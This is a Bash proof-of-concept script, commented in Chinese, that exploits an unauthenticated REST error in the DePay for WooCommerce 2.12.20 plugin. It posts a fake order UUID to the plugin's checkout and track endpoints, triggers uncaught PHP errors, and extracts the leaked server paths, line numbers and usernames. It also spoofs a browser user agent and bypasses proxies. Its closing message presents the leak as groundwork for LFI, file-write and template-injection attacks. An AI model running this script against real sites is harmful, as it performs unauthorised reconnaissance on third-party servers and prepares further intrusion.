#!/usr/bin/env bash
# DePay for WooCommerce 2.12.20 —— 免鉴权 REST 未捕获异常 → 绝对路径/源码行号/系统用户名泄露
#
# 根因：includes/class-depay-wc-payments-rest.php
#   :111  $order = wc_get_order( $order_id );        // 不存在的 id → false，未判空
#   :113  if ( $order->has_status('completed') ... ) // 调方法 → 未捕获 Error
#   :182  $total = $order->get_total();              // track 端点同一根因
# 两个路由均 permission_callback = __return_true → 零凭据。
# 放大条件：WP_DEBUG_DISPLAY = true（生产应为 false）。
#
# 用法：bash depay_checkouts_error_leak.sh https://<target> [--compare]
#   --compare  额外下载 wordpress.org 官方 2.12.20 包并核对 :113/:182 行内容
#
# 注意：必须直连源站 IPv4。经 mitm/HTTP 代理出口会在 TLS 层被切断
#       （curl code=000 / "TLS alert ... unexpected eof"），故全程 --noproxy '*' -4。

set -u

T="${1:-}"
[ -z "$T" ] && { echo "usage: bash $0 https://<target> [--compare]"; exit 2; }
T="${T%/}"
DO_CMP=0; [ "${2:-}" = "--compare" ] && DO_CMP=1

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
ID='9b2f1a3c-4d5e-4f60-8a9b-0c1d2e3f4a5b'   # 任意不存在的 uuid
HIT=0

req() {  # $1=label $2=path $3=extra curl args...
  local label="$1" path="$2"; shift 2
  echo "===== [$label] POST $T$path"
  curl -sk --noproxy '*' -4 -A "$UA" -m 30 -D /tmp/depay_${label}.hdr \
       -o /tmp/depay_${label}.body -w '[http %{http_code}] [%{size_download}B]\n' \
       -X POST "$T$path" "$@"
  sed -n '1p;/^[Cc]ontent-[Tt]ype/p' /tmp/depay_${label}.hdr
  echo "--- body (head) ---"
  head -c 2000 /tmp/depay_${label}.body; echo
  if grep -qE 'Uncaught Error|Fatal error|class-depay-wc-payments-rest\.php:(113|182)' /tmp/depay_${label}.body; then
    echo ">>> [HIT] $label 命中：未捕获异常泄漏"
    HIT=1
  else
    echo ">>> [MISS] $label"
  fi
  echo
}

echo "== 0) 校准：REST 根可达 =="
curl -sk --noproxy '*' -4 -A "$UA" -m 30 "$T/wp-json/" -o /tmp/depay_root.body \
     -w '[root %{http_code}] [%{size_download}B]\n'
grep -oE '"(namespaces|routes)"' /tmp/depay_root.body | head -2
echo

if grep -q 'depay/wc' /tmp/depay_root.body 2>/dev/null; then
  echo ">>> namespaces 中出现 depay/wc，路由确认存在"
else
  echo ">>> 警告：REST 根未直接列出 depay/wc（可能被裁剪），仍继续直接打路由"
fi
echo

# 端点一：checkouts/{id}  空 body
req checkouts "/wp-json/depay/wc/checkouts/$ID" -H 'Accept: application/json' --data ''

# 端点二：checkouts/{id}/track  最小业务参数
req track "/wp-json/depay/wc/checkouts/$ID/track" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'blockchain=ethereum&to_token=0xdead'

# 端点三：默认 HTML 通道对照（同一缺陷，双通道取信息更全的一条）
req checkouts_html "/wp-json/depay/wc/checkouts/$ID"

echo "== 泄露要素提取 =="
grep -hoE '(Uncaught Error|Fatal error): [^"\\n]{0,160}' /tmp/depay_checkouts.body /tmp/depay_track.body 2>/dev/null | sort -u
grep -hoE '"file":"[^"]+"|"line":[0-9]+' /tmp/depay_checkouts.body 2>/dev/null | sort -u
grep -hoE '(/home|/var/www|/www|/data)/[A-Za-z0-9._/-]+' /tmp/depay_*.body 2>/dev/null | sort -u | head -20

if [ "$DO_CMP" = "1" ]; then
  echo
  echo "== 版本/根因对齐：下载官方 2.12.20 包核对行号 =="
  W=$(mktemp -d)
  curl -sL -m 60 -o "$W/depay.zip" \
    "https://downloads.wordpress.org/plugin/depay-payments-for-woocommerce.2.12.20.zip" \
    && unzip -o -q "$W/depay.zip" -d "$W/x" \
    && F="$W/x/depay-payments-for-woocommerce/includes/class-depay-wc-payments-rest.php" \
    && echo "-- :111-113 --" && sed -n '111,113p' "$F" \
    && echo "-- :182 --"   && sed -n '180,184p' "$F" \
    || echo "下载/解包失败，跳过对齐"
fi

echo
if [ "$HIT" = "1" ]; then
  echo "结论：命中 DePay 2.12.20 免鉴权 REST 未捕获异常 → 路径/行号泄露（WP_DEBUG_DISPLAY=on）。"
  echo "      泄露内容可直接用于 LFI/文件写入/模板注入类路径构造与版本匹配。"
  exit 0
else
  echo "结论：未命中。排查：401/403 rest_forbidden → 版本不同或被安全插件改路由；"
  echo "      404 rest_no_route → 插件未装；500 但无细节 → 缺陷成立但 WP_DEBUG_DISPLAY=off；"
  echo "      code=000 → 走了代理出口，检查 --noproxy '*' 与 -4。"
  exit 1
fi